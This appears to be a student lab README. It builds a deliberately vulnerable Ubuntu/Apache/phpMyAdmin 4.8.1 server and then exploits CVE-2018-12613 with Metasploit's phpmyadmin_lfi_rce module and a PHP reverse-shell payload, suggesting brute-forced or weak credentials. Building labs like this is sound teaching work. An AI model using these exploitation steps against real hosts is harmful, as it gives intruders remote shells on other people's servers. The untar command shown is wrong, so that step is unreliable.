# CVE-2018-12613
Software Used:

Ubuntu Base image

Mysql version:

Apache2

Php 7.4

PhpMyadmin 4.8.1

## Build Steps
First setup and network an Ubuntu Server VM. This will be the target machine that will contain the vulnerability on it. Next utilizing sudo permissions run the following command:

`Sudo apt-get install apache2`

Using another machine we went to the target machine's IP and then once the Apache2 screen showed up we knew that the page worked. Next we ran the command:

`sudo apt-get install mysql-server`

To secure our Database we ran:

`sudo mysql_secure_installation`

We chose no for all the prompts then reloaded the privileges. We then ran the command `sudo mysql -u root -p` to ensure that our db installation worked.

We then created a database called “phpmyadmin” using the following command:

`Create database <databasename>`

Then we went and installed php and got it setup with our webserver utilizing the following command:

`sudo apt-get install php libapache2-mod-php`

To test the php Installation we utilized the following commands to get a phpinfo page.

`sudo nano /var/www/html/info.php`

Make the file look like [this](https://github.com/richnadeau/Capstone/blob/main/CVE-2018-12613/phpinfotest/info.php).

`sudo systemctl restart apache2`

Then to test the installation we went to the /info.php
![](https://github.com/richnadeau/Capstone/raw/main/CVE-2018-12613/Screenshots/info.phppage.PNG?raw=true)


##Installing the Vulnerability
First we had to download the file with the proper version of PHPMyAdmin, which was 4.8.1. This was downloaded from the phpMyAdmin archives using the command:

`wget https://files.phpmyadmin.net/phpMyAdmin/4.8.1/phpMyAdmin-4.8.1-english.tar.xz`

Next we untar the program and move the files to the ‘/usr/share/phpmyadmin’ directory.

`tar -cvf phpMyAdmin-4.8.1-english.tar.xz`

`mv phpMyAdmin-4.8.1-english /usr/share/phpmyadmin`

The we changed the permissions to allow for the operation of the services without a hitch utilizing the commands as follows:

`sudo chown -R www-data /usr/share/phpmyadmin`

`sudo chmod -R 755 /usr/share/phpmyadmin`

Next we create and move a phpmyadmin.conf into the `/etc/apache2/conf-available/phpmyadmin.conf` as well as the sample php config file.

`sudo cp /usr/share/phpmyadmin/config.sample.inc.php /usr/share/phpmyadmin/config.inc.php`

`sudo cp phpmyadmin.conf /etc/apache2/conf-available/phpmyadmin.conf`

This file should look like [this](https://github.com/BigMike-Champ/Capstone/blob/main/phpmyadmin.conf).

Then you have to run the commands:

`sudo apt install php-mysql`

`sudo nano /etc/php/7.4/apache2/php.ini and then go and change the line in the php.ini file to appear as follows:`

`extension=mysqli.so`

Should look like [this](https://github.com/richnadeau/Capstone/blob/main/CVE-2018-12613/phpini/php.ini). after you are done editing.

Then the target should be accessible at /phpmyadmin!
![](https://github.com/richnadeau/Capstone/raw/main/CVE-2018-12613/Screenshots/phpmyadminwebpage.PNG?raw=true)


## Exploitation Steps

First fire up Metasploit as you normally would on a Kali VM on the same network with the following commands:

`sudo service postgresql start`

`sudo msfdb init`

`sudo msfconsole`

Then utilizing the module `use exploit/multi/http/phpmyadmin_lfi_rce` and the following options will have to be set:

Password:(Obtained through an attack such as password brute forcing)

RHOSTS: [Target IP]

Username:[Obtained through an attack or perhaps a weak config]

Next the payload must be selected using the command:

Set payload `php/reverse_php`

Then use the command `exploit -j` and `sessions -i 1` to run the exploit and access the shell on the target box!
![](https://github.com/richnadeau/Capstone/raw/main/exploit.PNG?raw=true)


CVE Description: The CVE is CVE-2018-12613